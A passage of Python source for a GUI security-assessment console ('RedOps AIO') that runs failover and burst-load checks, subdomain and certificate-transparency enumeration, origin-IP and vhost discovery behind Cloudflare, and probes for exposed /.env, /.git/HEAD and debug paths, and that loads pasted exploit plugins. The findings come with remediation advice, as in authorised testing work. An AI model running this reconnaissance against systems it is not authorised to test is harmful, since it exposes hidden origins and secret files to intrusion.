        emit_finding(findings, on_finding, "HIGH" if err_5xx > 0 else "PASS",
                     "FRACTURE", probe_url,
                     f"Contention burst ({burst_count} reqs @ {burst_concurrency} workers) p95={p95}ms",
                     f"statuses={hist}",
                     "Tune worker pools and upstream timeouts if 5xx occurs under burst load.", b_dt)


# ============================================================================
# Failover / enumeration
# ============================================================================

async def run_failover_breakers(
    registry: HotReloadRegistry, samples: int, concurrency: int, timeout: float,
    findings: List[Finding], on_finding: Optional[Callable[[Finding], None]] = None,
    app_headers: Optional[Dict[str, str]] = None,
) -> Dict[str, Any]:
    primaries = [n for n in registry.nodes if n.tier == "primary"]
    fallbacks = [n for n in registry.nodes if n.tier == "fallback"]
    sem = asyncio.Semaphore(max(1, concurrency))

    async def _eval_node(node: EndpointNode) -> Dict[str, Any]:
        breaker = registry.breakers[node.url]
        t0 = time.perf_counter()
        lats: List[float] = []
        statuses: List[Optional[int]] = []
        failures = 0
        skips = 0
        parsed = urllib.parse.urlparse(node.url)
        host = parsed.hostname or ""
        if not host:
            return {"url": node.url, "priority": node.priority, "tier": node.tier,
                    "healthy": False, "breaker_state": breaker.state,
                    "p50_ms": 0.0, "p95_ms": 0.0, "failures": samples, "skips": 0}
        use_tls = parsed.scheme.lower() == "https"
        port = parsed.port or (443 if use_tls else 80)
        host_hdr = format_host_header(host, port)
        p_qs = (parsed.path or "/") + (f"?{parsed.query}" if parsed.query else "")

        async def _call() -> None:
            nonlocal failures, skips
            async with sem:
                if not breaker.allow_request():
                    skips += 1
                    return
                code, _h, _b, d_ms, _e = await async_raw_http(
                    host, port, use_tls, host, host_hdr, "GET", p_qs,
                    extra_headers=app_headers, timeout=timeout, max_body=8192,
                )
                lats.append(d_ms)
                statuses.append(code)
                if code is not None and code < 500:
                    breaker.record_success()
                else:
                    failures += 1
                    breaker.record_failure()

        await asyncio.gather(*[_call() for _ in range(max(1, samples))])
        elapsed = (time.perf_counter() - t0) * 1000.0
        s_lat = sorted(lats)
        p50 = round(statistics.median(s_lat), 2) if s_lat else 0.0
        p95 = round(s_lat[min(len(s_lat) - 1, max(0, math.ceil(0.95 * len(s_lat)) - 1))], 2) if s_lat else 0.0
        ok = failures == 0 and any(c is not None and c < 500 for c in statuses)
        if breaker.state == "OPEN":
            emit_finding(findings, on_finding, "HIGH", "BREAKER", node.url,
                         f"Circuit breaker OPEN ({breaker.consecutive_failures} consecutive failures)",
                         f"failures={failures}/{samples} skips={skips}",
                         "Inspect upstream health and recovery cooldown configuration.", elapsed)
        return {"url": node.url, "priority": node.priority, "tier": node.tier,
                "healthy": ok, "breaker_state": breaker.state,
                "p50_ms": p50, "p95_ms": p95, "failures": failures, "skips": skips}

    p_out = [await _eval_node(p) for p in primaries]
    f_out = [await _eval_node(f) for f in fallbacks]
    healthy_fb = [f for f in f_out if f["healthy"]]

    for pr in p_out:
        if not pr["healthy"]:
            if healthy_fb:
                fb = healthy_fb[0]
                emit_finding(findings, on_finding, "HIGH", "FAILOVER", pr["url"],
                             f"Primary P{pr['priority']} degraded; active fallback ready -> {fb['url']}",
                             f"failures={pr['failures']} fallback_p95={fb['p95_ms']}ms",
                             "Restore degraded primary node.", 0.0)
            else:
                emit_finding(findings, on_finding, "CRITICAL", "FAILOVER", pr["url"],
                             f"Primary P{pr['priority']} failed with ZERO healthy fallbacks",
                             f"failures={pr['failures']} breaker={pr['breaker_state']}",
                             "Restore primary or provision healthy fallback endpoint.", 0.0)
        else:
            emit_finding(findings, on_finding, "PASS", "FAILOVER", pr["url"],
                         f"Primary P{pr['priority']} healthy (p50={pr['p50_ms']}ms p95={pr['p95_ms']}ms)",
                         f"breaker={pr['breaker_state']} healthy_fallbacks={len(healthy_fb)}/{len(f_out)}", "", 0.0)
    return {"primaries": p_out, "fallbacks": f_out}


async def run_advanced_enumeration(
    domains: Sequence[str], subdomains: Sequence[str], wordlist_path: str,
    ct_discovery: bool, vhost_probe: bool, concurrency: int, timeout: float,
    findings: List[Finding], on_finding: Optional[Callable[[Finding], None]] = None,
    app_headers: Optional[Dict[str, str]] = None,
) -> Dict[str, Any]:
    roots = sorted({d.strip().lower().rstrip(".") for d in domains if d.strip()})
    extra_words = load_wordlist(wordlist_path)
    all_subs: List[str] = list(dict.fromkeys([*(s.strip().lower().strip(".") for s in subdomains if s.strip()), *DEFAULT_SUBDOMAINS, *extra_words]))
    candidate_hosts: Set[str] = set()
    loop = asyncio.get_running_loop()
    for r in roots:
        candidate_hosts.add(r)
        for sub in all_subs:
            candidate_hosts.add(f"{sub}.{r}")
        if ct_discovery:
            ct_set = await loop.run_in_executor(None, lambda dom=r: query_crtsh_sync(dom, timeout=min(10.0, timeout * 2)))
            candidate_hosts.update(ct_set)

    sorted_candidates = sorted(candidate_hosts)
    sem = asyncio.Semaphore(max(1, concurrency))
    live_records: List[Dict[str, Any]] = []
    cf_pool: List[Tuple[str, Set[str], str, str]] = []
    direct_pool: List[Tuple[str, List[str], Set[str], str, str]] = []
    resolved_ip_to_hosts: Dict[str, List[str]] = {}

    async def _enum_one(host: str) -> None:
        t0 = time.perf_counter()
        async with sem:
            try:
                infos = await asyncio.wait_for(loop.getaddrinfo(host, 443, proto=socket.IPPROTO_TCP), timeout=timeout)
                ips = sorted({i[4][0] for i in infos})
            except Exception:
                ips = []
            if not ips:
                return
            for ip in ips:
                resolved_ip_to_hosts.setdefault(ip, []).append(host)
            priv_ips = [ip for ip in ips if is_non_public_ip(ip)]
            if priv_ips:
                emit_finding(findings, on_finding, "HIGH", "ENUM", host,
                             f"Public DNS resolves to non-public IP(s): {priv_ips}", f"all_ips={ips}",
                             "Remove internal/loopback/RFC1918 records from public DNS zones.",
                             (time.perf_counter() - t0) * 1000.0)
            sans: Set[str] = set()
            tls_ver = ""
            try:
                ctx_s = ssl.create_default_context()
                _, w_tls = await asyncio.wait_for(asyncio.open_connection(host, 443, ssl=ctx_s, server_hostname=host), timeout=timeout)
                try:
                    sobj = w_tls.get_extra_info("ssl_object")
                    if sobj:
                        tls_ver = sobj.version() or ""
                        cert = sobj.getpeercert() or {}
                        sans = {v.lower() for k, v in cert.get("subjectAltName", ()) if k == "DNS"}
                finally:
                    w_tls.close()
                    await w_tls.wait_closed()
            except Exception:
                pass
            code, rh, body, dt, _ = await async_raw_http(
                connect_host=host, port=443, use_tls=True, sni_host=host, host_header=host,
                path_qs="/", extra_headers=app_headers, timeout=timeout,
            )
            body_hash = hashlib.sha256(body).hexdigest() if body else ""
            server_hdr = (rh.get("server") or [""])[0]
            powered_hdr = (rh.get("x-powered-by") or [""])[0]
            cf_ray = (rh.get("cf-ray") or [""])[0]
            cf_mitigated = (rh.get("cf-mitigated") or [""])[0]
            hsts_hdr = (rh.get("strict-transport-security") or [""])[0]
            behind_cf = any(is_cf_ip(ip) for ip in ips) or bool(cf_ray)
            direct_pub = [ip for ip in ips if not is_cf_ip(ip) and not is_non_public_ip(ip)]
            if behind_cf:
                cf_pool.append((host, sans, body_hash, server_hdr))
            if code == 403 and "challenge" in cf_mitigated.lower():
                emit_finding(findings, on_finding, "INFO", "CF-WAF", host,
                             "Cloudflare Managed Challenge active on / (HTTP 403)",
                             f"cf-mitigated={cf_mitigated} tls={tls_ver or 'n/a'}",
                             "Expected for browser-gated hosts; exempt API routes if programmatic clients need access.", dt)
            if direct_pub and code is not None:
                direct_pool.append((host, direct_pub, sans, body_hash, server_hdr))
                emit_finding(findings, on_finding, "HIGH", "ORIGIN", host,
                             f"Direct non-Cloudflare IP exposed: {direct_pub}",
                             f"HTTP={code} TLS={tls_ver or 'n/a'} server={server_hdr or 'n/a'}"
                             f" (edge={'CF' if behind_cf else 'DIRECT'})",
                             "Restrict origin firewall to Cloudflare IP ranges and enable Authenticated Origin Pulls.", dt)
            exposed: List[str] = []
            favicon_hash = ""
            if code is not None and not (code == 403 and "challenge" in cf_mitigated.lower()):
                nf_st, _nh, nf_b, _nm, _ne = await async_raw_http(
                    connect_host=host, port=443, use_tls=True, sni_host=host, host_header=host,
                    path_qs=f"/.well-known/aio-404-{os.urandom(4).hex()}", extra_headers=app_headers, timeout=timeout,
                )
                nf_h = hashlib.sha256(nf_b).hexdigest() if nf_b else ""
                for ep in ENUM_PATHS:
                    est, erh, eb, _em, _ee = await async_raw_http(
                        connect_host=host, port=443, use_tls=True, sni_host=host, host_header=host,
                        path_qs=ep, extra_headers=app_headers, timeout=timeout,
                    )
                    if est == 200:
                        eh = hashlib.sha256(eb).hexdigest() if eb else ""
                        if ep == "/favicon.ico" and eb:
                            favicon_hash = hashlib.md5(eb).hexdigest()
                            continue
                        if nf_st == 200 and (eh == nf_h or abs(len(eb) - len(nf_b)) < 32):
                            continue
                        ct = (erh.get("content-type") or [""])[0]
                        if ep in ("/.git/HEAD", "/.env", "/metrics", "/debug", "/debug/vars", "/debug/pprof/", "/swagger.json", "/openapi.json", "/api/openapi.json", "/server-status"):
                            if "text/html" in ct.lower() and ep in ("/.git/HEAD", "/.env"):
                                continue
                            exposed.append(ep)
                            emit_finding(findings, on_finding,
                                         "CRITICAL" if ep in ("/.git/HEAD", "/.env") else "HIGH",
                                         "ENUM", f"https://{host}{ep}",
                                         f"Exposed endpoint/artifact discovered: {ep}",
                                         f"content-type={ct} bytes={len(eb)}",
                                         f"Block public exposure of {ep} at edge WAF and reverse proxy.", dt)
                        else:
                            exposed.append(ep)
            live_records.append({
                "host": host, "ips": ips, "edge": "CF" if behind_cf else "DIRECT",
                "cf_mitigated": cf_mitigated, "hsts": bool(hsts_hdr),
                "http_status": code, "tls_version": tls_ver, "server": server_hdr,
                "x_powered_by": powered_hdr, "body_sha256": body_hash,
                "favicon_md5": favicon_hash, "exposed_paths": exposed,
            })

    await asyncio.gather(*[_enum_one(h) for h in sorted_candidates])

    for d_host, d_ips, d_sans, d_hash, d_srv in direct_pool:
        for c_host, c_sans, c_hash, c_srv in cf_pool:
            if d_host == c_host:
                continue
            shared_sans = sorted(d_sans & c_sans)
            same_body = bool(d_hash and d_hash == c_hash)
            if shared_sans or same_body:
                emit_finding(findings, on_finding, "CRITICAL", "ORIGIN", d_host,
                             f"Origin leak correlates direct IP {d_ips} with edge-proxied host '{c_host}'",
                             f"shared_SANs={shared_sans} same_body={same_body} direct_srv={d_srv} cf_srv={c_srv}",
                             "Rotate origin IP, lock origin ingress strictly to Cloudflare CIDRs, and enforce Authenticated Origin Pulls.", 0.0)

    vhost_hits: List[Dict[str, Any]] = []
    if vhost_probe:
        direct_ips_to_test = {
            ip: [h for h in sorted_candidates]
            for _, d_ips, _, _, _ in direct_pool
            for ip in d_ips
        }
        for ip, cand_list in direct_ips_to_test.items():
            first_sni = cand_list[0] if cand_list else ip
            ip_hdr = format_host_header(ip)
            base_st, _bh, base_b, _bm, _be = await async_raw_http(
                connect_host=ip, port=443, use_tls=True, sni_host=first_sni, host_header=ip_hdr,
                path_qs="/", extra_headers=app_headers, timeout=timeout,
            )
            base_h = hashlib.sha256(base_b).hexdigest() if base_b else ""
            for vh in cand_list[:120]:
                async with sem:
                    vst, _vh, vb, vdt, _ve = await async_raw_http(
                        connect_host=ip, port=443, use_tls=True, sni_host=vh, host_header=vh,
                        path_qs="/", extra_headers=app_headers, timeout=timeout,
                    )
                    vh_hash = hashlib.sha256(vb).hexdigest() if vb else ""
                    if vst is not None and vst != base_st and (vh_hash != base_h or len(vb) != len(base_b)):
                        vhost_hits.append({"ip": ip, "vhost": vh, "status": vst, "bytes": len(vb)})
                        emit_finding(findings, on_finding, "MEDIUM", "VHOST", f"{ip} [{vh}]",
                                     f"Distinct vhost response for Host '{vh}' on IP {ip} (HTTP {vst} vs default {base_st})",
                                     f"bytes={len(vb)} vs {len(base_b)}",
                                     "Confirm vhost routing; ensure internal vhosts are not reachable via direct IP.", vdt)
    return {
        "candidate_count": len(sorted_candidates),
        "live_hosts": live_records,
        "shared_ip_clusters": {ip: hs for ip, hs in resolved_ip_to_hosts.items() if len(hs) > 1},
        "vhost_hits": vhost_hits,
    }


def diff_baseline(current_enum: Dict[str, Any], baseline_path: Path, findings: List[Finding], on_finding: Optional[Callable[[Finding], None]] = None) -> None:
    if not baseline_path.exists():
        emit_finding(findings, on_finding, "INFO", "DRIFT", str(baseline_path), "Baseline not found; skipping drift diff", "", "", 0.0)
        return
    try:
        prev = json.loads(baseline_path.read_text(encoding="utf-8"))
    except Exception as exc:
        emit_finding(findings, on_finding, "MEDIUM", "DRIFT", str(baseline_path), f"Baseline parse error: {exc}", "", "", 0.0)
        return
    prev_hosts = {h["host"]: h for h in prev.get("enumeration", {}).get("live_hosts", []) if "host" in h}
    curr_hosts = {h["host"]: h for h in current_enum.get("live_hosts", []) if "host" in h}
    for h in sorted(set(curr_hosts) - set(prev_hosts)):
        emit_finding(findings, on_finding, "MEDIUM", "DRIFT", h, "New live subdomain/host appeared since baseline", f"ips={curr_hosts[h].get('ips')}", "Verify new host is authorized.", 0.0)
    for h in sorted(set(curr_hosts) & set(prev_hosts)):
        c, p = curr_hosts[h], prev_hosts[h]
        if c.get("ips") != p.get("ips"):
            emit_finding(findings, on_finding, "HIGH", "DRIFT", h, "DNS IP records changed since baseline", f"was={p.get('ips')} now={c.get('ips')}", "Verify authorized DNS change.", 0.0)
        if p.get("edge") == "CF" and c.get("edge") == "DIRECT":
            emit_finding(findings, on_finding, "CRITICAL", "DRIFT", h, "Host shifted from CF edge to DIRECT IP", f"now={c.get('ips')}", "Re-enable edge proxy and restrict origin.", 0.0)
        if bool(p.get("cf_mitigated")) != bool(c.get("cf_mitigated")):
            emit_finding(findings, on_finding, "MEDIUM", "DRIFT", h, "Cloudflare challenge state changed since baseline",
                         f"was={p.get('cf_mitigated') or 'none'} now={c.get('cf_mitigated') or 'none'}",
                         "Confirm WAF challenge rule change was intentional.", 0.0)


# ============================================================================
# Pipeline
# ============================================================================

async def execute_aio_pipeline(
    cfg: Dict[str, Any], on_finding: Optional[Callable[[Finding], None]] = None,
) -> Tuple[int, Dict[str, Any]]:
    all_findings: List[Finding] = []
    failover_snap: Dict[str, Any] = {"primaries": [], "fallbacks": []}
    enum_snap: Dict[str, Any] = {}
    plugin_snap: Dict[str, Any] = {"ran": 0, "total": 0}
    chaos_snap: Dict[str, Any] = {}
    app_headers = build_app_headers(cfg)

    registry = HotReloadRegistry(
        files=cfg.get("files", []),
        primaries=cfg.get("primary_urls", []),
        fallbacks=cfg.get("fallback_urls", []),
    )
    changed, cnt = registry.sync(force=True)
    if changed:
        emit_finding(all_findings, on_finding, "INFO", "RELOAD", "registry",
                     f"Loaded {cnt} endpoint nodes (reload_count={registry.reload_count})", "", "", 0.0)

    if registry.nodes:
        failover_snap = await run_failover_breakers(
            registry=registry,
            samples=int(cfg.get("samples", 4)),
            concurrency=int(cfg.get("concurrency", 12)),
            timeout=float(cfg.get("timeout", 5.0)),
            findings=all_findings, on_finding=on_finding,
            app_headers=app_headers,
        )

    target_url = str(cfg.get("target_url", "")).strip()
    if target_url:
        enabled = cfg.get("enabled_plugins")
        if enabled is not None and not isinstance(enabled, (set, list)):
            enabled = set(enabled)
        plugin_snap = await run_plugins(
            registry=PLUGIN_REGISTRY,
            enabled=(set(enabled) if enabled is not None else None),
            target_url=target_url,
            findings=all_findings, on_finding=on_finding, cfg=cfg,
        )

    if target_url and cfg.get("run_chaos", True):
        await run_chaos_suite(
            target_url=target_url,
            probe_path=str(cfg.get("probe_path", "/health")),
            stall_sec=float(cfg.get("stall_sec", 2.0)),
            rst_count=int(cfg.get("rst_count", 25)),
            burst_count=int(cfg.get("burst_count", 40)),
            burst_concurrency=int(cfg.get("burst_concurrency", 16)),
            timeout=float(cfg.get("timeout", 5.0)),
            findings=all_findings, on_finding=on_finding,
            app_headers=app_headers,
        )
        chaos_snap = {"ran": True}

    domains = list(cfg.get("domains", []))
    if domains:
        enum_snap = await run_advanced_enumeration(
            domains=domains, subdomains=list(cfg.get("subdomains", [])),
            wordlist_path=str(cfg.get("wordlist", "")),
            ct_discovery=bool(cfg.get("ct_discovery", False)),
            vhost_probe=bool(cfg.get("vhost_probe", False)),
            concurrency=int(cfg.get("concurrency", 12)),
            timeout=float(cfg.get("timeout", 5.0)),
            findings=all_findings, on_finding=on_finding,
            app_headers=app_headers,
        )
        baseline_str = str(cfg.get("baseline", "")).strip()
        if baseline_str:
            diff_baseline(enum_snap, Path(baseline_str), all_findings, on_finding=on_finding)

    if not all_findings:
        return 2, {}

    rank = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "PASS": 4, "INFO": 5}
    all_findings.sort(key=lambda f: (rank.get(f.severity, 9), f.module, f.target))
    counts = {k: 0 for k in rank}
    for f in all_findings:
        counts[f.severity] = counts.get(f.severity, 0) + 1

    report = {
        "generated_at": utc_now(),
        "reload_count": registry.reload_count,
        "summary": counts,
        "failover": failover_snap,
        "plugins": plugin_snap,
        "chaos": chaos_snap,
        "enumeration": enum_snap,
        "findings": [dataclasses.asdict(f) for f in all_findings],
    }

    out_paths: List[Path] = []
    for key in ("save_baseline", "json_out"):
        raw_path = str(cfg.get(key, "")).strip()
        if raw_path:
            out_paths.append(Path(raw_path))
    seen_paths: Set[str] = set()
    for p in out_paths:
        ks = str(p)
        if ks in seen_paths:
            continue
        seen_paths.add(ks)
        p.write_text(json.dumps(report, indent=2), encoding="utf-8")

    exit_code = 1 if (counts["CRITICAL"] > 0 or counts["HIGH"] > 0) else 0
    return exit_code, report


# ============================================================================
# Plugin persistence helpers
# ============================================================================

def load_plugin_state() -> Dict[str, bool]:
    if not PLUGIN_STATE_FILE.exists():
        return {}
    try:
        return json.loads(PLUGIN_STATE_FILE.read_text(encoding="utf-8"))
    except Exception:
        return {}


def save_plugin_state(state: Dict[str, bool]) -> None:
    try:
        PLUGIN_STATE_FILE.parent.mkdir(parents=True, exist_ok=True)
        PLUGIN_STATE_FILE.write_text(json.dumps(state, indent=2), encoding="utf-8")
    except Exception as exc:
        print(f"[plugin-state] save failed: {exc}", file=sys.stderr)


# ============================================================================
# GUI
# ============================================================================

class PluginManagerDialog:
    """Toplevel window: plugin list with checkboxes, refresh, custom author."""

    def __init__(self, parent: tk.Tk, registry: PluginRegistry) -> None:
        self.registry = registry
        self.top = tk.Toplevel(parent)
        self.top.title("Plugin Manager")
        self.top.geometry("800x580")
        self.top.configure(bg="#0d1117")
        self.vars: Dict[str, tk.BooleanVar] = {}

        top_frame = ttk.Frame(self.top, padding=8)
        top_frame.pack(fill=tk.X)
        ttk.Label(top_frame, text="Enabled plugins (persisted to ~/.redops/plugins.json)",
                  style="Title.TLabel").pack(anchor=tk.W)

        list_wrap = ttk.Frame(self.top, padding=(8, 0))
        list_wrap.pack(fill=tk.BOTH, expand=True)
        self.canvas = tk.Canvas(list_wrap, bg="#161b22", highlightthickness=0)
        self.inner = ttk.Frame(self.canvas, style="Card.TFrame")
        self.vscroll = ttk.Scrollbar(list_wrap, orient=tk.VERTICAL, command=self.canvas.yview)
        self.canvas.configure(yscrollcommand=self.vscroll.set)
        self.vscroll.pack(side=tk.RIGHT, fill=tk.Y)
        self.canvas.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        self._win = self.canvas.create_window((0, 0), window=self.inner, anchor=tk.NW)
        self.inner.bind("<Configure>", lambda _e: self.canvas.configure(scrollregion=self.canvas.bbox("all")))
        self.canvas.bind("<Configure>", lambda e: self.canvas.itemconfigure(self._win, width=e.width))

        btn_frame = ttk.Frame(self.top, padding=8)
        btn_frame.pack(fill=tk.X)
        ttk.Button(btn_frame, text="Refresh from disk", command=self._refresh).pack(side=tk.LEFT, padx=(0, 6))
        ttk.Button(btn_frame, text="Load Custom Plugin…", command=self._load_custom).pack(side=tk.LEFT, padx=(0, 6))
        ttk.Button(btn_frame, text="Save State", command=self._save).pack(side=tk.LEFT, padx=(0, 6))
        ttk.Button(btn_frame, text="Close", command=self.top.destroy).pack(side=tk.RIGHT)

        self.info_lbl = ttk.Label(self.top, text="", style="Text.TLabel")
        self.info_lbl.pack(anchor=tk.W, padx=8, pady=(0, 6))

        self._render()

    def _render(self) -> None:
        for w in self.inner.winfo_children():
            w.destroy()
        self.vars.clear()
        state = load_plugin_state()
        for name in self.registry.all_names():
            plugin = self.registry.plugins[name]
            row = ttk.Frame(self.inner, style="Card.TFrame", padding=6)
            row.pack(fill=tk.X, padx=4, pady=2)
            v = tk.BooleanVar(value=state.get(name, plugin.default_enabled))
            self.vars[name] = v
            ttk.Checkbutton(row, text=name, variable=v).pack(anchor=tk.W)
            src = self.registry.sources.get(name, "builtin")
            ttk.Label(row, text=f"[{plugin.category}] {plugin.description}  —  {src}",
                      style="Card.TLabel").pack(anchor=tk.W, padx=(22, 0))
        self.info_lbl.config(text=f"{len(self.registry.all_names())} plugins loaded")

    def _refresh(self) -> None:
        n = self.registry.discover(PLUGIN_DIRS)
        self._render()
        self.info_lbl.config(text=f"Refreshed: {n} new plugins from disk")

    def _load_custom(self) -> None:
        editor = PluginEditorDialog(self.top, self.registry)
        self.top.wait_window(editor.top)
        self._render()

    def _save(self) -> None:
        save_plugin_state({n: v.get() for n, v in self.vars.items()})
        self.info_lbl.config(text="State saved")


class PluginEditorDialog:
    """Paste-and-load plugin authoring dialog."""

    TEMPLATE = '''from __future__ import annotations
from __main__ import ExploitPlugin


class CustomScopedCheck(ExploitPlugin):
    name = "custom_scoped_check"
    description = "Verifies custom JSON API response posture with session/XSRF headers"
    category = "exploit"
    default_enabled = True
    author = "custom"

    async def run(self, ctx):
        st, h, b, ms, err = await ctx.req("GET", "/api/site")
        if st is None:
            ctx.emit("INFO", ctx.target_url, "probe failed", f"{err}", "", 0.0)
            return
        ctx.emit("PASS", ctx.base + "/api/site", f"API responded HTTP {st}", f"bytes={len(b)}", "", ms)
'''

    def __init__(self, parent: tk.Misc, registry: PluginRegistry) -> None:
        self.registry = registry
        self.top = tk.Toplevel(parent)
        self.top.title("Custom Plugin Editor")
        self.top.geometry("900x640")
        self.top.configure(bg="#0d1117")

        top = ttk.Frame(self.top, padding=8)
        top.pack(fill=tk.X)
        ttk.Label(top, text="Filename (must end .py):", style="Text.TLabel").pack(side=tk.LEFT)
        self.filename_var = tk.StringVar(value="custom_scoped_check.py")
        ttk.Entry(top, textvariable=self.filename_var, width=32).pack(side=tk.LEFT, padx=6)

        self.text = scrolledtext.ScrolledText(self.top, bg="#090d12", fg="#e6edf3",
                                              insertbackground="#e6edf3",
                                              font=("Consolas", 10), wrap=tk.WORD)
        self.text.pack(fill=tk.BOTH, expand=True, padx=8, pady=6)
        self.text.insert("1.0", self.TEMPLATE)

        btns = ttk.Frame(self.top, padding=8)
        btns.pack(fill=tk.X)
        ttk.Button(btns, text="Load Plugin", command=self._load).pack(side=tk.LEFT, padx=(0, 6))
        ttk.Button(btns, text="Cancel", command=self.top.destroy).pack(side=tk.RIGHT)

        self.status = ttk.Label(self.top, text="", style="Text.TLabel")
        self.status.pack(anchor=tk.W, padx=8, pady=(0, 6))

    def _load(self) -> None:
        fname = self.filename_var.get().strip()
        if not fname.endswith(".py"):
            self.status.config(text="Filename must end with .py")
            return
        if "/" in fname or "\\" in fname or ".." in fname:
            self.status.config(text="Filename must be a plain file name (no paths)")
            return
        code = self.text.get("1.0", tk.END)
        try:
            n = self.registry.load_from_code(code, fname)
        except Exception as exc:
            self.status.config(text=f"Load error: {type(exc).__name__}: {exc}")
            return
        if n > 0:
            self.status.config(text=f"Loaded {n} plugin(s) from {fname}")
            self.top.after(600, self.top.destroy)
        else:
            self.status.config(text="Loaded 0 plugins — check class inherits from ExploitPlugin")


class RedOpsAIOConsole:
    def __init__(self, root: tk.Tk, init_args: argparse.Namespace) -> None:
        self.root = root
        self.root.title("RedOps AIO Full Console — Scoped Perspectives, Enumeration, Failover, Plugins & Chaos")
        self.root.geometry("1340x950")
        self.root.configure(bg="#0d1117")

        self.ui_queue: queue.Queue[Tuple[str, Any]] = queue.Queue()
        self.findings: List[Finding] = []
        self.latest_report: Optional[Dict[str, Any]] = None
        self.running = False

        PLUGIN_REGISTRY.discover(PLUGIN_DIRS)

        self._setup_styles()
        self._build_layout(init_args)
        self._poll_queue()

    def _setup_styles(self) -> None:
        style = ttk.Style()
        try:
            style.theme_use("clam")
        except tk.TclError:
            pass
        style.configure("Bg.TFrame", background="#0d1117")
        style.configure("Card.TFrame", background="#161b22")
        style.configure("Title.TLabel", background="#0d1117", foreground="#58a6ff", font=("Consolas", 13, "bold"))
        style.configure("Text.TLabel", background="#0d1117", foreground="#e6edf3", font=("Consolas", 10))
        style.configure("Card.TLabel", background="#161b22", foreground="#e6edf3", font=("Consolas", 10))
        style.configure("Stat.TLabel", background="#161b22", foreground="#79c0ff", font=("Consolas", 10, "bold"))
        style.configure("Run.TButton", font=("Consolas", 10, "bold"), padding=6)

    def _build_layout(self, init: argparse.Namespace) -> None:
        outer = ttk.Frame(self.root, style="Bg.TFrame", padding=10)
        outer.pack(fill=tk.BOTH, expand=True)

        ttk.Label(outer, text="RED-OPS AIO FULL CONSOLE — SCOPED PERSPECTIVES · CF-WAF · SPA/XSRF · PLUGIN HUB · CHAOS",
                  style="Title.TLabel").pack(anchor=tk.W, pady=(0, 8))

        card = ttk.Frame(outer, style="Card.TFrame", padding=10)
        card.pack(fill=tk.X, pady=(0, 8))

        ttk.Label(card, text="Scoped Domains:", style="Card.TLabel").grid(row=0, column=0, sticky=tk.W, padx=(0, 6), pady=3)
        self.domains_var = tk.StringVar(value=" ".join(init.domains) if init.domains else " ".join(DEFAULT_SCOPED_DOMAINS))
        ttk.Entry(card, textvariable=self.domains_var, width=52).grid(row=0, column=1, columnspan=2, sticky=tk.EW, pady=3)

        ttk.Label(card, text="Endpoint Lists:", style="Card.TLabel").grid(row=0, column=3, sticky=tk.E, padx=(8, 4), pady=3)
        self.files_var = tk.StringVar(value=" ".join(init.files))
        ttk.Entry(card, textvariable=self.files_var, width=28).grid(row=0, column=4, sticky=tk.EW, pady=3)
        ttk.Button(card, text="Add .txt/.json", command=self._pick_files).grid(row=0, column=5, padx=4, pady=3)

        ttk.Label(card, text="Target URL:", style="Card.TLabel").grid(row=1, column=0, sticky=tk.W, padx=(0, 6), pady=3)
        self.target_url_var = tk.StringVar(value=init.target_url)
        ttk.Entry(card, textvariable=self.target_url_var, width=28).grid(row=1, column=1, sticky=tk.EW, pady=3)

        path_box = ttk.Frame(card, style="Card.TFrame")
        path_box.grid(row=1, column=2, sticky=tk.W, pady=3)
        self.probe_var = tk.StringVar(value=init.probe_path)
        self.prot_var = tk.StringVar(value=init.protected_path)
        ttk.Entry(path_box, textvariable=self.probe_var, width=14).pack(side=tk.LEFT, padx=(0, 4))
        ttk.Entry(path_box, textvariable=self.prot_var, width=16).pack(side=tk.LEFT)

        ttk.Label(card, text="Wordlist:", style="Card.TLabel").grid(row=1, column=3, sticky=tk.E, padx=(8, 4), pady=3)
        self.wordlist_var = tk.StringVar(value=init.wordlist)
        ttk.Entry(card, textvariable=self.wordlist_var, width=28).grid(row=1, column=4, sticky=tk.EW, pady=3)
        ttk.Button(card, text="Browse", command=self._pick_wordlist).grid(row=1, column=5, padx=4, pady=3)

        auth_row = ttk.Frame(card, style="Card.TFrame")
        auth_row.grid(row=2, column=0, columnspan=6, sticky=tk.EW, pady=(4, 2))

        def _lbl(parent, text):
            return ttk.Label(parent, text=text, style="Card.TLabel")

        _lbl(auth_row, "Origin:").pack(side=tk.LEFT)
        self.origin_var = tk.StringVar(value=init.origin)
        ttk.Entry(auth_row, textvariable=self.origin_var, width=20).pack(side=tk.LEFT, padx=(2, 6))

        _lbl(auth_row, "Bearer:").pack(side=tk.LEFT)
        self.bearer_var = tk.StringVar(value=init.bearer_token)
        ttk.Entry(auth_row, textvariable=self.bearer_var, width=22).pack(side=tk.LEFT, padx=(2, 6))

        _lbl(auth_row, "X-XSRF-TOKEN:").pack(side=tk.LEFT)
        self.xsrf_var = tk.StringVar(value=init.xsrf_token)
        ttk.Entry(auth_row, textvariable=self.xsrf_var, width=20).pack(side=tk.LEFT, padx=(2, 6))

        _lbl(auth_row, "X-Socket-Id:").pack(side=tk.LEFT)
        self.socket_var = tk.StringVar(value=init.socket_id)
        ttk.Entry(auth_row, textvariable=self.socket_var, width=16).pack(side=tk.LEFT, padx=(2, 6))

        _lbl(auth_row, "Cookie:").pack(side=tk.LEFT)
        self.cookie_var = tk.StringVar(value=init.cookie)
        ttk.Entry(auth_row, textvariable=self.cookie_var, width=22).pack(side=tk.LEFT, padx=(2, 0), fill=tk.X, expand=True)

        opts = ttk.Frame(card, style="Card.TFrame")
        opts.grid(row=3, column=0, columnspan=6, sticky=tk.EW, pady=(4, 2))

        _lbl(opts, "Conc:").pack(side=tk.LEFT)
        self.conc_var = tk.StringVar(value=str(init.concurrency))
        ttk.Entry(opts, textvariable=self.conc_var, width=5).pack(side=tk.LEFT, padx=(2, 6))

        _lbl(opts, "Timeout(s):").pack(side=tk.LEFT)
        self.timeout_var = tk.StringVar(value=str(init.timeout))
        ttk.Entry(opts, textvariable=self.timeout_var, width=5).pack(side=tk.LEFT, padx=(2, 6))

        _lbl(opts, "Burst:").pack(side=tk.LEFT)
        self.burst_var = tk.StringVar(value=str(init.burst_count))
        ttk.Entry(opts, textvariable=self.burst_var, width=5).pack(side=tk.LEFT, padx=(2, 6))

        _lbl(opts, "Burst-Conc:").pack(side=tk.LEFT)
        self.burst_conc_var = tk.StringVar(value=str(init.burst_concurrency))
        ttk.Entry(opts, textvariable=self.burst_conc_var, width=5).pack(side=tk.LEFT, padx=(2, 6))

        _lbl(opts, "Samples:").pack(side=tk.LEFT)
        self.samples_var = tk.StringVar(value=str(init.samples))
        ttk.Entry(opts, textvariable=self.samples_var, width=5).pack(side=tk.LEFT, padx=(2, 8))

